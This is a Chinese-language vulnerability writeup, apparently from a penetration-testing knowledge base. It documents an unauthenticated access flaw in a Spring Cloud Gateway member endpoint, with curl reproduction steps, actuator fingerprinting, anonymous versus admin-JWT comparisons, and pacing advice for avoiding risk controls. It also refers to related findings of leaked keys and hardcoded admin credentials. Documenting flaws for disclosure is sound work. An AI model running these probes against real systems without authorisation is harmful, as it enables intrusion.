# ind 网关 POST /ind-member/member/memberInfo 未鉴权直达业务执行层

## 一、一句话结论

`POST https://<gw-host>/ind-member/member/memberInfo` 对任意请求者开放到**业务执行层**：

- body `{}` → `200 / 65B`，`{"body":null,"msg":"{valid.id.empty}","code":400,"success":false}`
  —— 这是业务参数校验错误，不是 404、不是网关兜底 ⇒ handler 真实存在；
- 补 `{"id":"1"}` 后（**不带任何 Authorization**）→ 业务层真实执行约 **30 秒**，再抛
  `200 / 113B` `{"body":null,"msg":"platform inner error,please make contact with the client service","code":500,"success":false}`
  （TTFB≈30.8s）；
- 带 ind 管理员 JWT 打同一 body → 响应与匿名请求**逐字节完全相同**（同 md5）
  ⇒ 网关（Spring Cloud Gateway）与下游服务**均未校验 Authorization**。

影响边界（low）：业务层依赖（DB/RPC）不可用，30 秒后抛 code500，**未取到任何字段级数据**
（无用户名、金额、状态、IP 列表）。本条只证到「未鉴权的业务执行入口」，未证到「会员数据可读」。

## 二、与既有条目的关系（别重复造轮子）

- **kb#674**：同宿主 `GET /actuator/health` 零凭据吐 11 个内部微服务发现名（discoveryClient.services）。
  本条用同一端点做**环境判型**，不重复其内容。
- **kb#676 / kb#1031**：ind-admin 前端 bundle 泄露 AES 密钥/接口清单、硬编码开发管理员口令 + TOTP 种子 → 管理员 JWT。
  本条与它们互补：那两条解决「拿身份」，本条证明「网关/下游连身份都没校验」。
- **kb#523 / #543**：Spring Cloud Gateway actuator 拓扑与隐藏 IP 回显。本条不是 actuator 面，是**业务 handler 面**。
- 库内无其它 `memberInfo` / `ind-member` 端点条目；本条为新增。

## 三、前置条件

1. 零账号 / 零 Cookie / 零 Authorization 即可匿名请求；若要做逐字节对照，另备一个 ind 管理员 JWT（可选）。
2. **必须 `curl --noproxy '*'` 直连**（走本机/平台代理会得 000、TLS EOF 或 body 被改写 = 假阴性）。
3. 目标是 Spring Cloud Gateway + 下游微服务：路径首段 = 服务名前缀，StripPrefix 后转发（`/ind-member/**` → ind-member 服务）。
   建议先 `GET /actuator/health` 确认 `discoveryComposite.discoveryClient.services`。
4. 只读、零写、零金额、零提现；单 `(host × path × body)` ≤ 1 发，间隔 ≥ 6s。
5. curl 超时要给足：业务层实测要 ~30s，`-m 20` 会无响应，属于**超时设置不足**而非目标挂死。

## 四、复现步骤（真实请求 / 真实回显）

```bash
GW=https://<gw-host>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
```

### 步骤 0 —— 环境判型（确认是网关，不是静态站/SPA）

```bash
curl -sS --noproxy '*' -A "$UA" "$GW/actuator/health" | head -c 400
# 期望 body 含 discoveryComposite.discoveryClient.services（11 个 ind-* 服务名）
# 没有这个结构 → 不是同一宿主或 actuator 已收口，换入口，别硬打
```

### 步骤 1 —— 参数校验层基线（证明 handler 存在）

```http
POST /ind-member/member/memberInfo HTTP/2
Host: <gw-host>
Content-Type: application/json
x-sys: 2

{}
```

```bash
curl -sS --noproxy '*' -A "$UA" -H 'Content-Type: application/json' -H 'x-sys: 2' \
  -d '{}' "$GW/ind-member/member/memberInfo" -w '\n%{http_code} %{size_download}\n'
```

实测：`HTTP 200 / 65B`

```json
{"body":null,"msg":"{valid.id.empty}","code":400,"success":false}
```

判据：这是**业务参数校验**语义（`valid.id.empty`），说明请求已穿过网关进入 handler；不是 404 兜底。

### 步骤 2 —— 推进到业务执行层（**不带** Authorization）

```http
POST /ind-member/member/memberInfo HTTP/2
Host: <gw-host>
Content-Type: application/json
x-sys: 2

{"id":"1"}
```

```bash
time curl -sS --noproxy '*' -m 45 -A "$UA" -H 'Content-Type: application/json' -H 'x-sys: 2' \
  -d '{"id":"1"}' "$GW/ind-member/member/memberInfo" -w '\nTTFB=%{time_starttransfer}s\n'
```

实测：

```
HTTP 200 / 113B
TTFB = 30.83s  (TOTAL = 30.83s)

{"body":null,"msg":"platform inner error,please make contact with the client service","code":500,"success":false}
```

判据：65B「{valid.id.empty}」→ 113B「platform inner error」的**形态切换**证明 id 参数被吃进业务逻辑；
30 秒执行耗时说明业务层真的在跑（不是静态兜底、不是 404）。

### 步骤 3 —— 带管理员 JWT 的逐字节对照（认证控制缺失的核心判据）

```bash
curl -sS --noproxy '*' -m 45 -A "$UA" -H 'Content-Type: application/json' -H 'x-sys: 2' \
  -H 'Authorization: <ADMIN_JWT>' -d '{"id":"<self-user-id>"}' \
  "$GW/ind-member/member/memberInfo" -o b_G1.body -D h_G1.hdr -w '%{http_code} %{size_download}\n'
md5sum b_G1.body
```

实测：`200 / 113B`，TTFB=30.88s，md5 `445293f9c7a7cbf5`，与步骤 2 的匿名响应**逐字节完全相同**。
其中 `<self-user-id>` 直接用该 JWT 自身的 userId（零跨账户、零他人数据）。

⇒ 网关层不消费 token，下游服务也不校验 Authorization；认证控制缺失成立。

### 步骤 4 —— 三类响应形态区分（防把业务层误判成网关兜底）

| 形态 | 实测样例 | 含义 |
|---|---|---|
| 网关本地兜底 | `200 / 87B` `{"code":404,"msg":"404 NOT_FOUND \"No static Resou… <path>.\""}`，**无** `x-response-encrypted`、**无** `x-ratelimit` | 路径未进网关路由表 |
| 下游无 handler | `200 / 9x–10xB` `No static Resou… <剥前缀后的余路径>.`，**带** `x-response-encrypted` + `x-ratelimit` | 网关转发了，但下游没有该 handler |
| **业务码（本条命中）** | `200 / 113B` `code:500` + TTFB≈30.8s | 进入业务执行层，业务逻辑真实运行 |

对照命令：

```bash
curl -sS --noproxy '*' -A "$UA" -H 'Content-Type: application/json' \
  -d '{"pageNo":1,"pageSize":10}' "$GW/ind-zzz<rand>/" -w '\n%{http_code} %{size_download}\n'
# 期望 200 / 87B 的网关本地 404 NOT_FOUND 兜底
```

注意：`x-response-encrypted: true` 与 `x-ratelimit-remaining: 999` 在 dev 网关是**固定回填**，
带不带都一样，**不能**作为鉴权判据。

## 五、判据表

| 观测 | 含义 |
|---|---|
| `{}` → `200/65B {"msg":"{valid.id.empty}","code":400}` | handler 存在，处于参数校验层 |
| `{"id":"1"}` → `200/113B code:500` + TTFB≈30.8s | 未鉴权进入业务执行层（核心） |
| 带管理员 JWT 与匿名响应 md5 相同 | 网关与下游均未校验 Authorization |
| 网关本地兜底 `200/87B 404 NOT_FOUND` 形态不同 | 排除「500 是网关兜底」的误判 |
| `x-response-encrypted` / `x-ratelimit` 恒定 | dev 网关固定回填，不能作判据 |

## 六、影响与边界（诚实口径）

已证实：

- 该 handler 在**未经任何认证**的情况下被外部请求驱动到业务执行层；
- 网关层（Spring Cloud Gateway）与下游服务均未校验 Authorization —— 管理员 JWT 与匿名请求得到逐字节相同的响应；
- 这是「内部微服务业务接口未做访问控制即暴露于公网」的直接证据。

未证实（不要写进报告）：

- 业务层依赖（DB/RPC）不可用，30 秒后抛 code500，**未取到任何字段级数据**
  （无用户名、金额、状态、IP 列表）；
- 「非预期读取会员数据」尚未成立，本轮只证到「未鉴权的业务执行入口」；
- 换参数类型/格式能否绕过 code500 落到数据层 —— 未验证。

⇒ 定 **low**。

## 七、失败时的常见原因

1. **走本机/平台代理** → 000、TLS EOF 或 body 被改写。必须 `--noproxy '*'`，这是第一假阴性来源。
2. **curl 超时太短**（如 `-m 20`）→ 业务层要 ~30s，会被误判成「无响应/挂死」。用 `-m 45`。
3. **只发 `{}` 就收工** → 只看到参数校验层，会漏掉业务执行层（本条的核心证据在补 id 之后）。
4. **把 `x-ratelimit-remaining` / `x-response-encrypted` 当鉴权判据** → 该头在 dev 网关为固定回填。
5. **把网关本地 `404 NOT_FOUND` 兜底当「handler 不存在」** → 必须用「下游 no-static-route」与「业务码 500」做三态区分。
6. **打主站前端域名而不是网关域名** → SPA 兜底 200 HTML，看不到 JSON。
7. **对同一 (host,path,body) 连发** → 无速率意义，且可能触发风控；单发即可，间隔 ≥6s。

## 八、证伪条件

- ① 该路径对不带 Authorization 的请求开始在下游被拒（401 / 业务码 5004）→ 影响面归零；
- ② 若 code500 被证明是网关侧超时兜底而非下游业务抛错 → 「进入业务执行层」需重判。
  当前 30.83s TTFB + 113B 明文业务文案与同批次网关兜底（87B `NOT_FOUND`）形态完全不同，故判为下游业务文案；
- ③ 换参数类型/格式能落到数据层并返回会员字段 → 影响从 low 升级，需重估；
- ④ `{}` 不再回 `{valid.id.empty}`（改为 404/401）→ handler 已下线或已加门。

## 九、落盘与复核清单

原始报文：`b_F1.body`（65B 基线）/ `b_G1.body`（113B 业务层）/ `h_F1.hdr` / `h_G1.hdr` / `b_anchor_post.body`（87B 网关兜底）。

复核顺序：actuator 判型 → `{}` 基线 → 补 id 看 30s+code500 → 带 JWT 比 md5 → 网关兜底对照。
全程只读、零写、零金额、零提现、零第三方、零口令提交。